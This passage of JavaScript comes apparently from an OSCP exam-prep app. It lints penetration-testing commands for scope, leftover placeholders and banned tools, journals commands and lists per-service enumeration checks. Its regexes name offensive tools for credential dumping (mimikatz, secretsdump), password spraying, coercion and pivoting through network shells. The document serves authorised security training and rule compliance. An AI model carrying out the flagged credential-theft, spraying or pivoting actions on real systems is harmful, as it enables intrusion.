function extractCommandHosts(cmd){const ips=[...cmd.matchAll(/\b(?:\d{1,3}\.){3}\d{1,3}\b/g)].map(m=>m[0]).filter(parseIPv4),urls=[...cmd.matchAll(/https?:\/\/([^\/:\s'\"]+)/gi)].map(m=>m[1]),ssh=[...cmd.matchAll(/\b(?:ssh|scp|sftp)\s+(?:-[^\s]+\s+)*(?:[^@\s]+@)?([a-z0-9._-]+\.[a-z0-9._-]+|(?:\d{1,3}\.){3}\d{1,3})/gi)].map(m=>m[1]);return[...new Set([...ips,...urls,...ssh])]}
function unresolvedTokens(cmd){const pats=[/\$TARGET\b/gi,/\$IP\b/gi,/\$RHOST\b/gi,/\$LHOST\b/gi,/\$LPORT\b/gi,/\$TARGET_URL\b/gi,/\$LDAP_URI\b/gi,/\$MSSQL_TARGET\b/gi,/\$SSH_TARGET\b/gi,/\$IMPACKET_TARGET\b/gi,/\$DOMAIN\b/gi,/\$DC_IP\b/gi,/\$BASE_DN\b/gi,/\$DC\b/gi,/\$AUTH_USER\b/gi,/\$AUTH_PASS\b/gi,/\$TARGET_HOST\b/gi,/\$EDGE_TARGET\b/gi,/\$CONTROLLED_PRINCIPAL\b/gi,/\$CONTROLLED_COMPUTER\b/gi,/\$SCOPE_CIDR\b/gi,/\$USER\b/gi,/<OPEN_PORTS>/gi,/<TARGET>/gi,/<IP>/gi,/\{U\}/g,/\{P\}/g,/\bPASSWORD\b/g,/\bUSERNAME\b/g,/\bDC_IP\b/g,/\bDOMAIN\b/g,/\bUSER\b/g,/DC=domain,DC=local/gi,/\bdomain\.local\b/gi,/\bLHOST\b(?!\s*=)/g,/\bLPORT\b(?!\s*=)/g];const out=[];pats.forEach(r=>{const m=cmd.match(r);if(m)out.push(...m)});return[...new Set(out)]}
function explicitLhosts(cmd){const out=[];for(const m of cmd.matchAll(/\bLHOST\s*=\s*((?:\d{1,3}\.){3}\d{1,3})/gi))out.push(m[1]);return[...new Set(out)].filter(parseIPv4)}
function lintCommand(cmd){const issues=[],add=(sev,title,why,code)=>issues.push({sev,title,why,code}),low=cmd.toLowerCase(),hosts=extractCommandHosts(cmd);if(guardConfig.checkPlaceholders){const toks=unresolvedTokens(cmd);if(toks.length)add('block','Unresolved placeholder(s) hain',toks.join(', ')+' abhi bhi command me dikh rahe hain.','placeholder')}if(guardConfig.requireScope&&normalizedScope().length){const outside=hosts.filter(h=>h!==guardConfig.lhost&&!isLocalCommandAddress(h)&&!hostInScope(h));if(outside.length)add('block','Explicit destination configured scope ke bahar hai',outside.join(', '),'scope')}if(guardConfig.lhost){const ls=explicitLhosts(cmd).filter(x=>x!==guardConfig.lhost);if(ls.length)add('warn','LHOST configured callback se alag hai',`Configured hai ${guardConfig.lhost}; command me hai ${ls.join(', ')}.`,'lhost')}
 if(/\bsqlmap\b|\bsqlninja\b/.test(low))add('block','Automatic exploitation tool mila','Current OSCP+ guide SQLmap/SQLninja-style automatic exploitation ko saaf mana karta hai.','rule-auto');
 if(/\b(nessus|openvas|nexpose|core impact|saint)\b/.test(low))add('block','Mass vulnerability scanner mila','Current OSCP+ guide mass vulnerability scanners ko mana karta hai.','rule-scan');
 if(/\b(chatgpt|deepseek|gemini|ollama|openai\s+api|llm\s+chat)\b/.test(low))add('block','AI/LLM usage ka reference mila','Exam aur reporting phase ke dauraan AI/LLM chatbots mana hain.','rule-ai');
 if(/\bresponder\b/.test(low))add('warn','Responder rule-sensitive hai','Responder allowed example hai, par poisoning/spoofing mana hai. Verify karo ki ye invocation wo actions nahi karta.','rule-responder'); if(/\bkerbrute\b/.test(low))add('warn','Kerbrute lockout-sensitive hai','Account lockout policy review karne ke baad sirf evidence se bani user/password hypothesis validate karo; uncontrolled spraying se bacho.','rule-kerbrute');
 if(/\b(?:hydra|medusa)\b/.test(low))add('warn','Online guessing lockout-sensitive hai','Lockout/rate-limit behavior review karne ke baad sirf chhoti evidence-derived shortlist use karo; instability ya unexpected failures par ruk jao.','rule-online-guess');
 if(/\b(?:nxc|netexec|crackmapexec)\b[^\n]*(?:-u|--username)\s+(?:users?\.txt|\$USERS)\b[^\n]*(?:-p|--password)\s+(?:passwords?\.txt|\$SHORTLIST|\$PASS(?:WORDS)?)\b/i.test(cmd)||/\bkerbrute\b[^\n]*(?:passwordspray|bruteuser|bruteforce)\b/i.test(cmd))add('warn','Credential spraying/list auth mila','Lockout/rate-limit behavior check karne ke baad sirf evidence-derived chhota set use karo. Pehle recovered credential reuse aur one-host validation ko tarjeeh do.','rule-spray');
 if(/\b(?:coercer|petitpotam)\b/.test(low))add('warn','Coercion/relay workflow rule-sensitive hai','Current exam rules review karne ke baad sirf exact hypothesis ke liye use karo; prohibited spoofing/poisoning ke saath kabhi mat jodo.','rule-coercion');
 if(/\b(nuclei)\b/.test(low))add('warn','Scanner automation rule-sensitive hai','OffSec mass vulnerability scanners aur automatic exploitation mana karta hai. Verify karo ki ye exact use current guide ke hisaab se manual/non-prohibited hai.','rule-nuclei');
 if(/\b(burp\s*pro|burpsuite[_ -]?pro|metasploit\s+pro|cobalt\s*strike)\b/.test(low))add('block','Commercial offensive tooling ka reference mila','Current OSCP+ restrictions covered commercial offensive tools/services ko mana karte hain.','rule-commercial');
 if(/\b(arpspoof|dnsspoof|ettercap)\b|\b(?:arp|dns|nbns|ip)\s+spoof/.test(low))add('block','Spoofing/poisoning pattern mila','Current guide IP/ARP/DNS/NBNS spoofing ko mana karta hai.','rule-spoof');
 const msfRestricted=/\bmsfconsole\b|\bmeterpreter\b|\buse\s+(?:exploit|auxiliary|post)\//.test(low),msfPivot=/\b(?:autoroute|socks_proxy|portfwd)\b|\broute\s+add\b/.test(low)&&/\b(?:meterpreter|msfconsole|use\s+)\b/.test(low);if(msfPivot)add('block','Metasploit pivoting pattern mila','Current OSCP+ FAQ kehta hai ki Metasploit pivoting ke liye use nahi ho sakta.','rule-msf-pivot');if(msfRestricted){const selected=targets.find(t=>t.id===guardConfig.msfTargetId);if(!selected)add('warn','Selected target ke bina restricted Metasploit functionality','Restricted Metasploit/Meterpreter usage ke liye commit kiya gaya ek target configure karo.','rule-msf-target');else{const bad=hosts.filter(parseIPv4).filter(ip=>ip!==selected.ip&&ip!==guardConfig.lhost);if(bad.length)add('block','Restricted Metasploit command doosre target ko reference karta hai',`Selected target hai ${selected.ip||targetLabel(selected)}; command reference karta hai ${bad.join(', ')}.`,'rule-msf-target');else add('info','Restricted Metasploit target configured hai',`Selected target: ${selected.ip||targetLabel(selected)}. Current guide kehta hai ki check ka use selected target ko commit kar deta hai.`,'rule-msf-info')}}if(!issues.length)add('good','Koi configured guard issue nahi mila','Ye sirf deterministic linting hai; phir bhi scope, prerequisites aur current official guide verify karo.','ok');return{issues,hosts}}
function guardIssuesHTML(r){return r.issues.map(i=>`<div class="guardIssue ${i.sev}"><div class="row" style="justify-content:space-between"><b>${esc(i.title)}</b><span class="guardSev">${esc(i.sev)}</span></div><div class="tiny" style="margin-top:5px">${esc(i.why)}</div></div>`).join('')}
async function guardedCopyText(text,label='Command',inlineEl=null,opts={}){text=String(text||'');const base=lintCommand(text);let issues=base.issues.map(i=>({...i}));if(opts.allowPlaceholders){issues=issues.map(i=>i.code==='placeholder'?{...i,sev:'warn',title:'Template placeholder(s) bache hain',why:i.why+' Execution se pehle unhe edit/replace karo.'}:i)}const result={...base,issues};if(inlineEl)inlineEl.innerHTML=guardIssuesHTML(result);const statusEl=opts.statusEl||null;const report=(ok,okText,failText)=>{if(statusEl)setCopyStatus(statusEl,ok,okText,failText)};const blockers=issues.filter(i=>i.sev==='block');if(blockers.length){toast(`${label} copy blocked — ${blockers.map(i=>i.title).join(' · ')}`);report(false,'',`${label} copy blocked — pehle ${blockers.length} guard issue theek karo${blockers.length===1?'':'s'} theek karo`);return false}const warnings=issues.filter(i=>i.sev==='warn');if(warnings.length){const ok=confirm('Guard warning(s):\n\n'+warnings.map(i=>'• '+i.title+': '+i.why).join('\n')+'\n\nPhir bhi copy karun?');if(!ok){toast(`${label} copy cancel ho gaya — guard warnings review karo`);report(false,'',`${label} copy cancel ho gaya — guard warnings review karo`);return false}}const ok=await copyText(text);toast(ok?`${label} guard ke baad copy ho gaya`:`${label} copy browser ne block kiya`);report(ok,`${label} guard ke baad copy ho gaya`,`${label} copy browser ne block kiya`);return ok}
function renderGuard(){if(!$('#scopeEntries'))return;$('#scopeEntries').value=normalizedScope().join('\n');$('#guardRequireScope').checked=guardConfig.requireScope!==false;$('#guardPlaceholder').checked=guardConfig.checkPlaceholders!==false;$('#guardLhost').value=guardConfig.lhost||'';$('#scopeEntries').defaultValue=$('#scopeEntries').value;$('#guardLhost').defaultValue=$('#guardLhost').value;const s=$('#guardMsfTarget');s.innerHTML='<option value="">Select nahi kiya / restricted Metasploit use nahi kar raha</option>'+targets.map(t=>`<option value="${esc(t.id)}">${esc(targetLabel(t))}</option>`).join('');s.value=guardConfig.msfTargetId||'';const e=normalizedScope();$('#scopeResolved').innerHTML=e.length?e.map(x=>`<span class="scopePill">${esc(x)}</span>`).join(''):'Koi scope configured nahi hai.';renderCockpitGuard()}
function saveGuard(){const lh=$('#guardLhost').value.trim();if(lh&&!parseIPv4(lh)){alert('LHOST valid IPv4 address hona chahiye (jaise 10.10.14.5). Guard save nahi hua.');return}guardConfig={entries:$('#scopeEntries').value.split(/[\s,;]+/).map(x=>x.trim()).filter(Boolean),requireScope:$('#guardRequireScope').checked,checkPlaceholders:$('#guardPlaceholder').checked,lhost:lh,msfTargetId:$('#guardMsfTarget').value};safeStoreSet(STORE+'guardConfig',JSON.stringify(guardConfig));v9Dirty=true;renderGuard();renderBuiltCommands();toast('Guard save ho gaya — '+guardConfig.entries.length+' scope entries')}$('#saveGuardConfig').onclick=saveGuard;$('#scopeFromTargets').onclick=()=>{const set=new Set([...normalizedScope(),...targets.map(t=>normalizeScopeEntry(t.ip)).filter(Boolean)]);$('#scopeEntries').value=[...set].join('\n');saveGuard()};$('#lintGuardCommand').onclick=()=>{$('#guardResults').innerHTML=guardIssuesHTML(lintCommand($('#guardCommand').value))};$('#openGuard').onclick=()=>{switchView('guardView');renderGuard()};function renderCockpitGuard(){const r=$('#cockpitGuard');if(!r)return;const e=normalizedScope();r.innerHTML=e.length?`<span class="guardStatus ok">${e.length} scope entr${e.length===1?'y':'ies'} configured hain</span><br><span class="tiny">Rule snapshot verified hai ${RULE_VERIFIED_DATE}; official guide is copy se upar hai.</span>`:'<span class="guardStatus warn">Scope allowlist configured nahi hai.</span><br><span class="tiny">Rule-sensitive linting phir bhi chalega, destination checks limited hain.</span>'}
const v10BuiltBase=renderBuiltCommands;renderBuiltCommands=function(){v10BuiltBase();const r=$('#cmdGuardInline');if(r)r.innerHTML=guardIssuesHTML(lintCommand($('#builtCommands').textContent||''))};

function inferJournalCategory(cmd){const l=cmd.toLowerCase();if(/\bnmap\b|ferox|ffuf|gobuster|whatweb|nikto|ldapsearch/.test(l))return'enum';if(/\bssh\b|evil-winrm|psexec|wmiexec|atexec|smbexec|mssqlclient/.test(l))return'access';if(/sudo\s+-l|find .*perm|winpeas|linpeas|whoami\s+\/priv|getcap|systemctl|schtasks/.test(l))return'privesc-enum';if(/ligolo|chisel|proxychains|ssh\s+-[ldr]|socat/.test(l))return'pivot';if(/local\.txt|proof\.txt|ipconfig|ip addr|ifconfig/.test(l))return'evidence';if(/hashcat|john|secretsdump|mimikatz/.test(l))return'credential';return'other'}
function cleanPromptCommand(line,mode='auto'){let s=line.replace(/\x1b\[[0-9;?]*[ -/]*[@-~]/g,'').trimEnd(),m;m=s.match(/^(?:PS\s+[^>]+>|[A-Za-z]:\\[^>]*>)\s*(.+)$/);if(m)return m[1].trim();m=s.match(/^(?:└─[$#]|[$#])\s*(.+)$/);if(m)return m[1].trim();m=s.match(/^[\w.@-]+(?::[^\n$#]+)?[$#]\s+(.+)$/);if(m)return m[1].trim();m=s.match(/^\s*\d+\s+(.+)$/);if((mode==='history'||mode==='auto')&&m)return m[1].trim();m=s.match(/^\s*\d{9,}:\d+;(.+)$/);if((mode==='history'||mode==='auto')&&m)return m[1].trim();return null}
function parseJournalText(text,mode='auto'){text=String(text??'');if(text.length>MAX_TEXT_INTAKE_CHARS)throw new Error('Journal input 10 MB text safety limit se zyada hai');const out=[],seen=new Set();for(const line of text.split(/\r?\n/)){const cmd=cleanPromptCommand(line,mode);if(!cmd||cmd.length<2||seen.has(cmd))continue;if(/^(?:Nmap scan report|Starting Nmap|PORT\s+STATE|uid=\d+|Windows IP Configuration)/i.test(cmd))continue;seen.add(cmd);const g=lintCommand(cmd);out.push({id:Date.now()+'-'+Math.random(),command:cmd,category:inferJournalCategory(cmd),selected:true,guard:g.issues.map(x=>x.sev),source:'transcript'})}return out.slice(0,1000)}
function renderJournalSelectors(){const s=$('#journalTarget');if(!s)return;s.innerHTML=targets.map(t=>`<option value="${esc(t.id)}">${esc(targetLabel(t))}</option>`).join('')||'<option value="">Koi target nahi</option>';s.value=activeTargetId||targets[0]?.id||''}
function renderJournalPreview(){const root=$('#journalPreview');if(!root)return;const b=journalPreview.filter(x=>x.guard.includes('block')).length,w=journalPreview.filter(x=>x.guard.includes('warn')).length;$('#journalPreviewStats').innerHTML=`<div class="tiny">Preview — apply karne tak save nahi hoga</div><div class="journalStat"><b>${journalPreview.length}</b><br><span class="tiny">commands</span></div><div class="journalStat"><b>${b}</b><br><span class="tiny">guard block</span></div><div class="journalStat"><b>${w}</b><br><span class="tiny">guard warning</span></div>`;$('#applyJournalPreview').disabled=!journalPreview.some(x=>x.selected);root.innerHTML=journalPreview.length?journalPreview.map((j,i)=>`<div class="journalRow"><input class="journalSelect" data-ji="${i}" type="checkbox" ${j.selected?'checked':''}><span class="chip">${esc(j.category)}</span><div class="journalCmd">${esc(j.command)}</div><span class="guardStatus ${j.guard.includes('block')?'bad':j.guard.includes('warn')?'warn':'ok'}">${j.guard.includes('block')?'BLOCK':j.guard.includes('warn')?'WARN':'OK'}</span></div>`).join(''):'Kuch parse nahi hua.';$$('.journalSelect').forEach(x=>x.onchange=()=>{journalPreview[+x.dataset.ji].selected=x.checked;renderJournalPreview()})}
function renderJournal(){const t=activeTarget(),body=$('#journalBody');if(!body||!t)return;$('#journalTarget').value=t.id;const q=($('#journalFilter').value||'').toLowerCase(),items=(t.journal||[]).filter(j=>!q||j.command.toLowerCase().includes(q)||j.category.toLowerCase().includes(q)||String(j.note||'').toLowerCase().includes(q));body.innerHTML=items.length?items.map(j=>{const g=lintCommand(j.command),sev=g.issues.some(x=>x.sev==='block')?'BLOCK':g.issues.some(x=>x.sev==='warn')?'WARN':'OK';return`<tr><td>${new Date(j.at).toLocaleString()}</td><td><select class="journalCatEdit" data-jid="${esc(j.id)}">${['enum','access','credential','privesc-enum','pivot','evidence','other'].map(c=>`<option ${c===j.category?'selected':''}>${c}</option>`).join('')}</select></td><td class="journalCmd">${esc(j.command)}</td><td><span class="guardStatus ${sev==='BLOCK'?'bad':sev==='WARN'?'warn':'ok'}">${sev}</span></td><td><input class="journalReport" data-jid="${esc(j.id)}" type="checkbox" ${j.includeReport!==false?'checked':''}></td><td><input class="journalNoteEdit" data-jid="${esc(j.id)}" value="${esc(j.note||'')}" placeholder="note"></td><td><button class="btn bad journalDel" data-jid="${esc(j.id)}">×</button></td></tr>`}).join(''):'<tr><td colspan="7" class="muted">Is target journal me koi command nahi hai.</td></tr>';$$('.journalCatEdit').forEach(x=>x.onchange=()=>{const j=t.journal.find(y=>y.id===x.dataset.jid);j.category=x.value;saveTargets();renderJournal()});$$('.journalReport').forEach(x=>x.onchange=()=>{const j=t.journal.find(y=>y.id===x.dataset.jid);j.includeReport=x.checked;saveTargets();renderReportJournalSummary()});$$('.journalNoteEdit').forEach(x=>x.onchange=()=>{const j=t.journal.find(y=>y.id===x.dataset.jid);j.note=x.value;saveTargets()});$$('.journalDel').forEach(x=>x.onclick=()=>{t.journal=t.journal.filter(y=>y.id!==x.dataset.jid);saveTargets();renderJournal();renderReportJournalSummary()})}
async function readJournalFiles(files){for(const f of files){try{assertImportFileSize(f,'Journal input');journalPreview.push(...parseJournalText(await f.text(),$('#journalParser').value));if(journalPreview.length>3000){journalPreview=journalPreview.slice(0,3000);toast('Browser stability ke liye journal preview 3000 commands tak capped hai')}}catch(e){toast(`Parse nahi ho saka: ${f.name}`)}}renderJournalPreview()}$('#journalFiles').onchange=e=>readJournalFiles([...e.target.files]);$('#parseJournalPaste').onclick=()=>{journalPreview=parseJournalText($('#journalPaste').value,$('#journalParser').value);renderJournalPreview()};$('#clearJournalPreview').onclick=()=>{journalPreview=[];$('#journalPaste').value='';renderJournalPreview()};$('#applyJournalPreview').onclick=()=>{const t=targets.find(x=>x.id===$('#journalTarget').value)||activeTarget();if(!t)return;const existing=new Set((t.journal||[]).map(x=>x.command));let n=0;journalPreview.filter(x=>x.selected).forEach(x=>{if(existing.has(x.command))return;t.journal.push({id:crypto.randomUUID?crypto.randomUUID():x.id,at:Date.now(),command:x.command,category:x.category,note:'',includeReport:true,source:x.source});existing.add(x.command);n++});if(n){logEvent(t,'journal',`Import hue ${n} unique command(s) command journal me`);saveTargets()}renderJournal();renderReportJournalSummary();toast(`${n} command(s) add hue`)};$('#journalTarget').onchange=e=>{setActiveTarget(e.target.value);renderJournal()};$('#journalFilter').oninput=renderJournal;$('#copyJournalCommands').onclick=async()=>{const t=activeTarget();await guardedCopyText((t?.journal||[]).map(x=>x.command).join('\n'),'Journal commands',null,{statusEl:$('#copyJournalCommands')})};
function journalMarkdown(t){const items=(t?.journal||[]).filter(x=>x.includeReport!==false);return items.length?`## Command Journal\n\n${items.map((j,i)=>`${i+1}. **${j.category}**\n\n\`\`\`bash\n${j.command}\n\`\`\`${j.note?`\n\nNote: ${j.note}`:''}`).join('\n\n')}\n`:''}$('#exportJournal').onclick=()=>{const t=activeTarget();if(t)downloadText(`OSCP-${safeName(t)}-command-journal.md`,journalMarkdown(t),'text/markdown')};function renderReportJournalSummary(){const root=$('#reportJournalSummary'),t=activeTarget();if(!root||!t)return;const items=(t.journal||[]).filter(x=>x.includeReport!==false);root.innerHTML=items.length?`<b>${items.length}</b> command(s) generated report me append honge.<div class="tiny">Inclusion Command Journal me manage karo.</div>`:'Report ke liye koi journal command select nahi hai.'}
const v10ReportMarkdownBase=reportMarkdown;reportMarkdown=function(t){return v10ReportMarkdownBase(t)+(t?.journal?.some(x=>x.includeReport!==false)?'\n\n'+journalMarkdown(t):'')};const v10RenderReportBase=renderReport;renderReport=function(){v10RenderReportBase();renderReportJournalSummary()};
const v10SessionPayloadBase=sessionPayload;sessionPayload=function(includeSecrets=false){const o=v10SessionPayloadBase(includeSecrets);o.app='OSCP-V10';o.version=10;o.guardConfig=guardConfig;return o};const v10RestoreBase=restoreV9Payload;restoreV9Payload=function(o){guardConfig=o?.guardConfig?normalizeGuardConfig(o.guardConfig):normalizeGuardConfig({});v10RestoreBase(o);guardConfig=normalizeGuardConfig(guardConfig);safeStoreSet(STORE+'guardConfig',JSON.stringify(guardConfig));renderGuard();renderAllV10()};
function journalCount(){return targets.reduce((n,t)=>n+(t.journal?.length||0),0)}const v10HealthBase=renderSessionHealth;renderSessionHealth=function(){v10HealthBase();const root=$('#sessionHealth');if(root)root.innerHTML+=`<div class="healthBox"><div class="healthNum">${journalCount()}</div><div class="tiny">journal commands</div></div><div class="healthBox"><div class="healthNum">${normalizedScope().length}</div><div class="tiny">scope entries</div></div>`};
function renderAllV10(){renderAllV9();renderGuard();renderJournalSelectors();renderJournalPreview();renderJournal();renderReportJournalSummary();renderCockpitGuard()}const v10Switch=switchView;switchView=function(id){v10Switch(id);if(id==='guardView')renderGuard();if(id==='journalView'){renderJournalSelectors();renderJournal();renderJournalPreview()}};

/* ===== V11 Expert Operator / Coverage / Credential Debt ===== */
window.__OSCP_CORE_STAGE__='v11';
let expertPrefs=safeStoredRecord(STORE+'expertPrefs',{rotation:30,break:120});expertPrefs={...expertPrefs,rotation:Number.isFinite(+expertPrefs.rotation)?Math.min(240,Math.max(5,Math.round(+expertPrefs.rotation))):30,break:Number.isFinite(+expertPrefs.break)?Math.min(360,Math.max(15,Math.round(+expertPrefs.break))):120};
const SERVICE_PLAYBOOKS={
 FTP:{ports:[21],tag:'[PORT:21]',checks:[['banner','Banner/version capture karo',/ftp|21\/tcp/i],['anon','Anonymous/login path try karo',/ftp.*anonymous|anonymous.*ftp|ftp\s+.*@/i],['list','Recursively list karo / files inspect karo',/ftp.*ls|ftp.*dir|wget.*ftp:|curl.*ftp:/i],['write','Writable upload tabhi check karo jab appropriate ho',/ftp.*put\s|ftp.*upload/i]]},
 SSH:{ports:[22],tag:'[PORT:22]',checks:[['banner','Exact SSH/version capture karo',/nmap.*22|ssh-keyscan|ssh\s+-v/i],['cred','Mile hue credentials/keys test karo',/^ssh\s|sshpass| -i\s+.*ssh|ssh\s+.*@/i],['keys','Shell ke baad keys/config inspect karo',/\.ssh|authorized_keys|id_rsa|id_ed25519/i]]},
 SMTP:{ports:[25,465,587],tag:'[PORT:25]',checks:[['banner','Banner/capabilities capture karo',/smtp|ehlo|helo/i],['users','User enumeration exposed hai to check karo',/vrfy|expn/i],['relay','Relay tabhi validate karo jab relevant/safe ho',/rcpt to:|mail from:/i]]},
 POP3:{ports:[110,995],tag:'[PORT:110]',checks:[['banner','POP3 banner/capabilities capture karo',/pop3|\bCAPA\b|openssl\s+s_client[^\n]*995/i],['auth','Sirf justified/recovered credential validate karo',/\bUSER\s+[^\n]+\bPASS\b|curl[^\n]*pop3/i],['mail','Auth ke baad sirf objective ke kaam ke messages inspect karo',/\bLIST\b|\bRETR\s+\d+/i]]},
 IMAP:{ports:[143,993],tag:'[PORT:143]',checks:[['banner','IMAP banner/capabilities capture karo',/imap|CAPABILITY|openssl\s+s_client[^\n]*993/i],['auth','Sirf justified/recovered credential validate karo',/\bLOGIN\b|curl[^\n]*imap/i],['mail','Auth ke baad useful mailboxes/messages inspect karo',/\bSELECT\b|\bFETCH\b|\bLIST\b[^\n]*mail/i]]},
 DNS:{ports:[53],tag:'[PORT:53]',checks:[['records','Records/SRV query karo',/\bdig\b|nslookup|host\s+/i],['axfr','Known zone par AXFR try karo',/axfr/i],['hosts','Mile hue hostnames vhost/hosts mapping me daalo',/\/etc\/hosts|resolve|vhost|ffuf.*host:/i]]},
 WEB:{ports:[80,443,8000,8080,8443,8888],tag:'[WEB:ENUM]',checks:[['host','Hostname/vhost/TLS names confirm karo',/whatweb|curl.*-i|openssl s_client|ffuf.*host:/i],['source','Source/robots/sitemap inspect karo',/robots\.txt|sitemap|view-source|curl.*robots/i],['content','Content discovery karo',/ferox|gobuster|ffuf.*-u|dirsearch/i],['auth','Authentication/default creds/session inspect karo',/login|signin|burp|cookie/i],['params','Parameters/API/manual functionality test karo',/burp|curl.*[?&]|api|postman/i],['backup','Backups/config/source exposure dhoondho',/\.bak|\.old|backup|\.git|\.env|config/i]]},
 SMB:{ports:[139,445],tag:'[PORT:445]',checks:[['guest','Null/guest/basic access try karo',/smbclient.*-n|smbclient.*-l|nxc smb.*-u ['\"]{0,1}['\"]|guest/i],['shares','Shares enumerate karo',/--shares|smbclient\s+-l|smbmap/i],['users','Users/RPC, agar relevant ho',/rpcclient|--users|enum4linux/i],['files','Accessible files inspect karo',/smbclient.*-c|recurse|prompt off|get\s+/i],['creds','Mile hue credentials test karo',/nxc smb.*-u|smbclient.*-u/i]]},
 LDAP:{ports:[389,636,3268,3269],tag:'[AD:LDAP]',checks:[['base','Naming context/domain pata karo',/ldapsearch.*namingcontexts|rootdse/i],['objects','Users/groups/computers enumerate karo',/ldapsearch.*objectclass|bloodhound-ce-python|sharphound/i]]},
 KERBEROS:{ports:[88],tag:'[AD:KERBEROS]',checks:[['time','Kerberos debugging se pehle DNS/DC/time confirm karo',/\bdate\b|ntpdate|timedatectl|rdate/i],['users','Domain users banao/validate karo',/kerbrute|GetNPUsers|ldapsearch.*samaccountname/i],['asrep','AS-REP candidates check karo',/GetNPUsers/i],['spn','Creds ke baad SPNs check karo',/GetUserSPNs/i]]},
 RPCBIND:{ports:[111],tag:'[PORT:111]',checks:[['rpc','Registered RPC programs enumerate karo',/rpcinfo\s+-p|nmap[^\n]*rpcinfo/i],['map','Mile hue RPC programs ko asli service/port se map karo',/rpcinfo|program version protocol port/i]]},
 MSRPC:{ports:[135],tag:'[PORT:135]',checks:[['epm','RPC endpoint mapper enumerate karo',/impacket-rpcdump|rpcdump\.py|nmap[^\n]*msrpc-enum/i],['map','Interesting UUIDs/endpoints ko concrete service ya agli hypothesis se map karo',/rpcdump|msrpc-enum|endpoint mapper|\buuid\b/i]]},
 NFS:{ports:[2049],tag:'[LINUX:NFS]',checks:[['rpc','Rpcbind exposed ho to RPC map me NFS/mountd confirm karo',/rpcinfo.*(?:nfs|mountd)|(?:nfs|mountd).*rpcinfo/i],['exports','Exports list karo',/showmount/i],['mount','Mount karke permissions inspect karo',/mount.*nfs|mount -t nfs/i]]},
 SNMP:{ports:[161],tag:'[PORT:161]',checks:[['community','Known/default community manually test karo',/snmpwalk|snmpget/i],['intel','Users/processes/software/routes enumerate karo',/snmpwalk/i]]},
 MSSQL:{ports:[1433],tag:'[PORT:1433]',checks:[['auth','Credentials validate karo',/nxc mssql|mssqlclient/i],['context','DB/login/impersonation context enumerate karo',/mssqlclient|select.*system_user|execute as|impersonat/i],['links','Linked-server/context tabhi check karo jab mile',/sp_linkedservers|openquery|linked server/i]]},
 ORACLE:{ports:[1521],tag:'[PORT:1521]',checks:[['listener','Listener/version/status capture karo',/oracle-tns-version|tnscmd10g.*(?:version|status)|1521\/tcp/i],['service','Evidence ya ek focused discovery path se SID/service name pehchano',/odat(?:\.py)?\s+sidguesser|oracle-sid-brute|service_name|sid=/i],['auth','Ek justified credential validate karo, inline password expose kiye bina',/sqlplus\s+-L|sqlplus\s+[^\n]*@/i],['context','Auth ke baad, module chunne se pehle DB user/roles/version record karo',/session_roles|v\$version|select\s+user|current_user/i]]},
 MYSQL:{ports:[3306],tag:'[PORT:3306]',checks:[['auth','Credentials validate karo',/mysql\s+-h|nxc.*mysql/i],['data','Databases/config secrets enumerate karo',/show databases|information_schema|mysql.*-e/i]]},
 RDP:{ports:[3389],tag:'[PORT:3389]',checks:[['auth','Mile hue credentials validate karo',/nxc rdp|xfreerdp|rdesktop/i]]},
 WINRM:{ports:[5985,5986],tag:'[PORT:5985]',checks:[['auth','Credentials validate karo',/nxc winrm|evil-winrm/i],['shell','Authorized ho to stable shell lo aur phir se enumerate karo',/evil-winrm/i]]},
 REDIS:{ports:[6379],tag:'[PORT:6379]',checks:[['auth','Auth/config/data exposure check karo',/redis-cli/i]]},
 DOCKER:{ports:[2375,2376],tag:'[PORT:2375]',checks:[['version','Docker API/version aur TLS/auth requirement confirm karo',/docker[^\n]*version|curl[^\n]*(?:2375|2376)[^\n]*\/version/i],['inventory','Containers/images tabhi enumerate karo jab API access confirm ho',/docker[^\n]*\bps\b|containers\/json|docker[^\n]*images/i],['control','Kisi bhi host-impacting action se pehle daemon context aur exact control primitive confirm karo',/docker[^\n]*\binfo\b|docker[^\n]*inspect/i]]},
 ELASTICSEARCH:{ports:[9200],tag:'[PORT:9200]',checks:[['version','Elasticsearch version/cluster identity capture karo',/curl[^\n]*9200[^\n]*\/?(?:\s|$)|elasticsearch/i],['indices','Data query karne se pehle indices/aliases list karo',/_cat\/indices|_aliases/i],['data','Sirf specific useful index/document query karo',/_search|_doc\//i]]},
 MONGODB:{ports:[27017],tag:'[PORT:27017]',checks:[['auth','Auth check karo aur databases/collections enumerate karo',/mongosh|mongo\s+--host/i]]},
 POSTGRES:{ports:[5432],tag:'[PORT:5432]',checks:[['banner','PostgreSQL/version/TLS confirm karo',/nmap.*5432|postgres|pgsql/i],['auth','Discovered/default credentials tabhi validate karo jab justified ho',/psql\s|PGPASSWORD/i],['data','Auth ke baad databases/roles/config enumerate karo',/\\l|pg_database|pg_roles|show all/i]]},
 VNC:{ports:[5900],tag:'[PORT:5900]',checks:[['banner','VNC/security type confirm karo',/vnc-info|vncviewer|5900\/tcp/i],['auth','Sirf justified/default/recovered credentials validate karo',/vncviewer|hydra.*vnc|medusa.*vnc/i]]},
 TELNET:{ports:[23],tag:'[PORT:23]',checks:[['banner','Telnet banner/login behavior capture karo',/telnet|23\/tcp/i],['auth','Sirf justified/recovered credentials try karo',/^telnet\s|hydra.*telnet/i]]},
 RSYNC:{ports:[873],tag:'[PORT:873]',checks:[['modules','Exposed rsync modules list karo',/rsync.*::|873\/tcp/i],['files','Sirf useful module content inspect karo',/rsync.*::/i]]}
};
function genericServicePlaybook(p){
 const port=+p?.port||0,proto=String(p?.proto||'tcp').replace(/[^a-z]/gi,'')||'tcp',portEsc=String(port).replace(/[.*+?^${}()|[\]\\]/g,'\\$&');
 const fingerprint=new RegExp(String.raw`(?:nmap[^\n]*(?:-p(?:ort)?\s*${portEsc}\b)|\b${portEsc}/${proto}\b)`,'i');
 const manual=new RegExp(String.raw`(?:nc|ncat|telnet|curl|openssl\s+s_client|socat)[^\n]*(?:[:\s])${portEsc}\b`,'i');
 return{tag:'[SERVICE:UNKNOWN]',checks:[
  ['fingerprint','Exact port/service/version capture karo',fingerprint],
  ['manual','Is exact protocol/application se manually interact karo',manual],
  ['hypothesis','Ek evidence-backed agla test map karo; exact-version exploit sirf prerequisites ke baad',/(?!)/]
 ]}
}

function upgradeV11Target(t){t=upgradeV10Target(t);t.coverage=plainRecord(t.coverage)?t.coverage:{};for(const k of Object.keys(t.coverage)){if(!plainRecord(t.coverage[k]))delete t.coverage[k]}t.firstTouched=Number.isFinite(+t.firstTouched)?+t.firstTouched:(+t.updated||Date.now());return t}
targets=targets.map(upgradeV11Target);
